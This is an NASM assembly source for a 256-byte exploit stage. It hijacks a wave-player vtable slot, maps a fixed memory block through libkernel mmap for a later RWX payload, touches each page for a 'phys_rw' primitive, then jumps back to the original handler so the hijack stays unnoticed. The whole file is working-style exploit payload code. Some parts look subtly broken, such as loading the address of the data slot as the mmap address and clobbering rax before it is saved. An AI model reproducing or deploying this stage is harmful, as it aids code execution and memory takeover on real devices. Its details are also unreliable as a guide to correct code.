; VI-Radio own block bootstrap (R1) — 256 B, self-contained, data at +0xC0.
; Replaces asm/ownload.asm. Entered via one-shot wave-player vtable slot-0 swap.
; Behaviour: lock cmpxchg [flag],0->1 -> save caller-saved regs -> call [fn_mmap]
; (flags 0x5012, size 0x40000) -> save result -> call [fn_error] -> read *__error -> errno
; -> touch every page (if result >= 0) -> set flag=2 -> jmp [old] on EVERY call.
; nasm -f bin -o own_block_bootstrap.bin own_block_bootstrap.asm

BITS 64

%define BM_WINDOW_SZ   256
%define BM_OFF_FLAG    0xC0
%define BM_OFF_ERR     0xC4
%define BM_OFF_RESULT  0xC8
%define BM_OFF_OLD     0xD0
%define BM_OFF_FN_MMAP 0xD8
%define BM_OFF_FN_ERR  0xE0
%define BM_OFF_BLK     0xE8
%define BM_OFF_SIZE    0xF0

%define MMAP_FLAGS     0x5012      ; MAP_ANON|MAP_EXCL|MAP_FIXED|MAP_PRIVATE
%define PAGE_SZ        0x1000

org 0

entry:
    ; One-shot guard: lock cmpxchg [flag], 1 (0 -> 1, only one winner)
    ; cmpxchg compares EAX with [flag]; expected-old (free) value is 0.
    xor     eax, eax              ; expected = 0
    mov     ecx, 1                ; new = 1
    lock cmpxchg [rel flag], ecx  ; if [flag]==0: [flag]=1, ZF=1; else ZF=0, EAX=[flag]
    jne     .already_running      ; if ZF=0 (flag was not 0), another thread won

    ; Winner: save all caller-saved registers (x86-64 SysV ABI)
    push    rax
    push    rcx
    push    rdx
    push    rsi
    push    rdi
    push    r8
    push    r9
    push    r10
    push    r11
    push    rbp
    mov     rbp, rsp
    and     rsp, -16              ; 16-byte stack alignment for call

    ; Load arguments for mmap from our data block
    lea     rdi, [rel blk]        ; addr (blk)
    mov     esi, 0x40000          ; len (SZ)
    mov     edx, 3                ; prot = RW (PROT_READ|PROT_WRITE); RWX set by payload after map
    mov     ecx, MMAP_FLAGS       ; flags = 0x5012
    or      r8, -1                ; fd = -1
    xor     r9d, r9d              ; offset = 0
    call    [rel fn_mmap]         ; rax = mmap result (or negative errno)

    ; Save mmap result around the __error call (rax is clobbered)
    push    rax                   ; save mmap result

    ; Call __error to get the errno pointer, then dereference it
    call    [rel fn_error]        ; rax = &errno
    mov     eax, [rax]            ; eax = *errno
    mov     [rel err], eax        ; store errno

    ; Restore mmap result for page-touch and result storage
    pop     rax                   ; rax = mmap result
    mov     [rel result], rax     ; store mmap result

    ; Touch every page of the mapped block so phys_rw finds them (only on success)
    test    rax, rax              ; negative = error (mmap returns -errno)
    js      .touch_done           ; skip touch if mmap failed
    mov     rdx, 0
.touch_loop:
    cmp     rdx, 0x40000
    jge     .touch_done
    mov     byte [rax + rdx], 0
    add     rdx, PAGE_SZ
    jmp     .touch_loop
.touch_done:

    ; Signal completion: flag = 2
    mov     dword [rel flag], 2

    ; Restore stack and registers
    mov     rsp, rbp
    pop     rbp
    pop     r11
    pop     r10
    pop     r9
    pop     r8
    pop     rdi
    pop     rsi
    pop     rdx
    pop     rcx
    pop     rax

.already_running:
    ; EVERY call (winner or loser) jumps to the original entry so audio never stalls
    jmp     [rel old]

; --- Data at EXACTLY +0xC0 (must match block_mapper.h BM_OFF_*) ---
.org 0xC0
flag:       dd 0                ; +0xC0: u32 (0=free, 1=running, 2=done)
err:        dd 0                ; +0xC4: u32 errno
result:     dq 0                ; +0xC8: u64 mmap return
old:        dq 0                ; +0xD0: u64 original vtable slot 0
fn_mmap:    dq 0                ; +0xD8: u64 libkernel mmap
fn_error:   dq 0                ; +0xE0: u64 libkernel __error
blk:        dq 0                ; +0xE8: u64 target block base
size:       dq 0x40000          ; +0xF0: u64 target block size

; Pad to exactly 256 bytes (0x100)
times BM_WINDOW_SZ - ($ - $$) db 0
